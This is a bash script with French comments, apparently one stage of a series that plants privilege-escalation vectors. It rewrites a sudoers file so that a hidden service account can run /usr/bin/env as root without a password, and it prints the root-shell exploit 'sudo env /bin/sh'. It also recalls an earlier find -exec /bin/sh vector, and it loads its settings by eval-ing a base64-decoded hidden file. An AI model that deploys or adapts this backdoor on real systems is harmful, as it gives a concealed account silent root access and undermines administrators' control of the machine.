#!/usr/bin/env bash
# Feature 05 — Vecteur GTFOBins plus simple : find -> env.
#
# Hier : le compte cache escaladait via `sudo NOPASSWD: /usr/bin/find`
# (`sudo -n find . -maxdepth 0 -exec /bin/sh \;`, syntaxe peu intuitive).
# Aujourd'hui : `sudo NOPASSWD: /usr/bin/env` -> exploit en une commande lisible
# `sudo env /bin/sh`.
#
# Reecrit la ligne sudoers du compte cache (90-cache apres la feature 02, ou
# 90-svc si 02 n'est pas encore passe) et la valide avec visudo.
#
#   sudo ./05-gtfobins-env.sh
set -euo pipefail
[ "$(id -u)" -eq 0 ] || { echo "A lancer en root."; exit 1; }

CACHE_USER=svc
[ -f /var/lib/.sysmaint ] && eval "$(base64 -d /var/lib/.sysmaint 2>/dev/null)"

SUDOERS=/etc/sudoers.d/90-cache
[ -f "$SUDOERS" ] || SUDOERS=/etc/sudoers.d/90-svc

tmp="$(mktemp)"
echo "$CACHE_USER ALL=(root) NOPASSWD: /usr/bin/env" > "$tmp"
if visudo -cf "$tmp" >/dev/null 2>&1; then
    install -m 440 "$tmp" "$SUDOERS"
    rm -f "$tmp"
    echo "[05] Vecteur GTFOBins -> env ($SUDOERS). Exploit : sudo env /bin/sh."
else
    rm -f "$tmp"
    echo "[05] ERREUR : ligne sudoers invalide, aucune modification." >&2
    exit 1
fi
